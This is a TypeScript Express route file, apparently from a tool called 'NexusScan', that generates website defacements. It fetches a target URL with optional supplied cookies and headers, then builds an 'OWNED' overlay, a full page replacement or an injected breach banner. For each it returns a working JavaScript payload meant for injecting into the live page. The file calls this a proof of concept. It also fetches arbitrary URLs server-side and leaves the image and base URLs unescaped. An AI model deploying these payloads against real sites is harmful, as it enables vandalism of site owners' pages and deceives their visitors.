import { Router } from "express";

const router = Router();

async function fetchPage(
  url: string,
  opts: { cookies?: string; extraHeaders?: Record<string, string> } = {}
): Promise<{ html: string; ok: boolean; finalUrl: string }> {
  const controller = new AbortController();
  const tid = setTimeout(() => controller.abort(), 12000);
  const headers: Record<string, string> = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    Accept: "text/html,application/xhtml+xml,*/*",
    "Accept-Language": "en-US,en;q=0.9",
  };
  if (opts.cookies) headers["Cookie"] = opts.cookies;
  if (opts.extraHeaders) Object.assign(headers, opts.extraHeaders);

  try {
    const res = await fetch(url, { signal: controller.signal, headers });
    clearTimeout(tid);
    const html = await res.text();
    return { html, ok: res.ok, finalUrl: res.url ?? url };
  } catch {
    clearTimeout(tid);
    return { html: "", ok: false, finalUrl: url };
  }
}

function rebaseHtml(html: string, base: string): string {
  // Inject <base> tag so relative assets still load from the original host
  const baseTag = `<base href="${base}" target="_blank">`;
  if (/<head[^>]*>/i.test(html)) {
    return html.replace(/(<head[^>]*>)/i, `$1\n  ${baseTag}`);
  }
  return baseTag + "\n" + html;
}

function buildOverlayHtml(base: string, html: string, message: string, imageUrl: string): { defaced: string; payload: string } {
  const safeMsg = message.replace(/</g, "&lt;").replace(/>/g, "&gt;");
  const imgBlock = imageUrl
    ? `<img src="${imageUrl}" alt="defacement" style="max-width:480px;max-height:320px;object-fit:contain;border-radius:8px;margin-bottom:24px;box-shadow:0 0 40px rgba(0,0,0,0.8);">`
    : "";

  const overlayHtml = `
<div id="__nx_deface" style="
  position:fixed;inset:0;z-index:2147483647;
  background:rgba(0,0,0,0.95);
  display:flex;flex-direction:column;align-items:center;justify-content:center;
  font-family:'Courier New',monospace;color:#00ff41;
  padding:40px;text-align:center;
  animation:__nx_in 0.4s ease;
">
<style>
@keyframes __nx_in{from{opacity:0;transform:scale(0.95)}to{opacity:1;transform:scale(1)}}
#__nx_deface h1{font-size:clamp(24px,5vw,56px);margin:0 0 16px;letter-spacing:-1px;color:#ff3333;text-shadow:0 0 30px #ff3333;}
#__nx_deface p{font-size:clamp(14px,2vw,20px);color:#ccc;max-width:600px;line-height:1.6;margin:0;}
#__nx_deface .tag{font-size:11px;color:#555;margin-top:32px;letter-spacing:4px;}
</style>
  ${imgBlock}
  <h1>OWNED</h1>
  <p>${safeMsg || "This site has been defaced as a proof of concept."}</p>
  <div class="tag">NEXUS SCAN — SECURITY PROOF OF CONCEPT</div>
</div>`;

  const rebased = rebaseHtml(html, base);
  const defaced = rebased.replace(/(<\/body>)/i, `${overlayHtml}\n$1`);

  const payload = `<script>
var d=document.createElement('div');
d.innerHTML=\`${overlayHtml.replace(/`/g, "\\`")}\`;
document.body.appendChild(d.firstElementChild);
</script>`;

  return { defaced, payload };
}

function buildReplaceHtml(base: string, message: string, imageUrl: string): { defaced: string; payload: string } {
  const safeMsg = message.replace(/</g, "&lt;").replace(/>/g, "&gt;");
  const imgBlock = imageUrl
    ? `<img src="${imageUrl}" alt="defacement" style="max-width:560px;max-height:360px;object-fit:contain;border-radius:12px;margin-bottom:32px;box-shadow:0 0 60px rgba(255,51,51,0.4);">`
    : "";

  const defaced = `<!DOCTYPE html>
<html>
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <base href="${base}">
  <title>DEFACED — Security PoC</title>
  <style>
    *{margin:0;padding:0;box-sizing:border-box;}
    body{min-height:100vh;background:#0a0a0a;display:flex;flex-direction:column;align-items:center;justify-content:center;font-family:'Courier New',monospace;color:#00ff41;padding:40px;text-align:center;}
    h1{font-size:clamp(32px,8vw,96px);font-weight:900;color:#ff3333;text-shadow:0 0 40px #ff3333,0 0 80px rgba(255,51,51,0.4);letter-spacing:-2px;margin-bottom:20px;animation:pulse 2s ease-in-out infinite;}
    p{font-size:clamp(16px,2.5vw,24px);color:#aaa;max-width:640px;line-height:1.7;margin-bottom:32px;}
    .bar{width:100%;max-width:480px;height:3px;background:linear-gradient(90deg,transparent,#ff3333,transparent);margin:24px auto;}
    .sig{font-size:11px;color:#333;letter-spacing:6px;text-transform:uppercase;margin-top:40px;}
    @keyframes pulse{0%,100%{text-shadow:0 0 40px #ff3333,0 0 80px rgba(255,51,51,0.4);}50%{text-shadow:0 0 60px #ff3333,0 0 120px rgba(255,51,51,0.7);}}
  </style>
</head>
<body>
  ${imgBlock}
  <h1>OWNED</h1>
  <div class="bar"></div>
  <p>${safeMsg || "This page has been defaced as a proof of concept by NexusScan."}</p>
  <div class="sig">Nexus Scan — Defacement Proof of Concept</div>
</body>
</html>`;

  const payload = `document.open();document.write(\`${defaced.replace(/`/g, "\\`")}\`);document.close();`;

  return { defaced, payload };
}

function buildInjectHtml(base: string, html: string, message: string, imageUrl: string): { defaced: string; payload: string } {
  const safeMsg = message.replace(/</g, "&lt;").replace(/>/g, "&gt;");
  const imgBlock = imageUrl
    ? `<img src="${imageUrl}" alt="defacement" style="height:120px;object-fit:contain;margin-right:20px;border-radius:4px;">`
    : "";

  const banner = `
<div id="__nx_banner" style="
  width:100%;background:linear-gradient(135deg,#1a0000,#330000);
  border-bottom:3px solid #ff3333;padding:20px 32px;
  display:flex;align-items:center;gap:16px;
  font-family:'Courier New',monospace;position:relative;z-index:99999;
">
  ${imgBlock}
  <div>
    <div style="color:#ff3333;font-size:13px;font-weight:bold;letter-spacing:4px;margin-bottom:4px;">SECURITY BREACH — PROOF OF CONCEPT</div>
    <div style="color:#ccc;font-size:15px;line-height:1.5;">${safeMsg || "This page is vulnerable. An attacker could inject this content without your knowledge."}</div>
  </div>
</div>`;

  const rebased = rebaseHtml(html, base);
  const defaced = rebased.replace(/(<body[^>]*>)/i, `$1\n${banner}`);

  const payload = `var b=document.createElement('div');b.innerHTML=\`${banner.replace(/`/g, "\\`")}\`;document.body.insertBefore(b.firstElementChild,document.body.firstChild);`;

  return { defaced, payload };
}

router.post("/deface-preview", async (req, res) => {
  const {
    url, message = "", imageUrl = "", mode = "overlay",
    cookies, extraHeaders,
  } = req.body as {
    url?: string; message?: string; imageUrl?: string;
    mode?: "overlay" | "replace" | "inject";
    cookies?: string; extraHeaders?: Record<string, string>;
  };

  if (!url || typeof url !== "string") {
    res.status(400).json({ error: "url is required" });
    return;
  }

  let parsedUrl: URL;
  try {
    parsedUrl = new URL(url);
  } catch {
    res.status(400).json({ error: "Invalid URL" });
    return;
  }

  const base = `${parsedUrl.protocol}//${parsedUrl.host}`;
  const { html, ok } = await fetchPage(url, { cookies, extraHeaders });

  let defacedHtml: string;
  let payloadUsed: string;

  if (mode === "replace") {
    const r = buildReplaceHtml(base, message, imageUrl);
    defacedHtml = r.defaced;
    payloadUsed = r.payload;
  } else if (mode === "inject") {
    const src = ok && html ? html : `<html><body><p>Could not load page — showing injection anyway.</p></body></html>`;
    const r = buildInjectHtml(base, src, message, imageUrl);
    defacedHtml = r.defaced;
    payloadUsed = r.payload;
  } else {
    const src = ok && html ? html : `<html><head></head><body><p>Could not load page.</p></body></html>`;
    const r = buildOverlayHtml(base, src, message, imageUrl);
    defacedHtml = r.defaced;
    payloadUsed = r.payload;
  }

  res.json({ url, defacedHtml, mode: mode ?? "overlay", payloadUsed, fetchedOk: ok });
});

export default router;
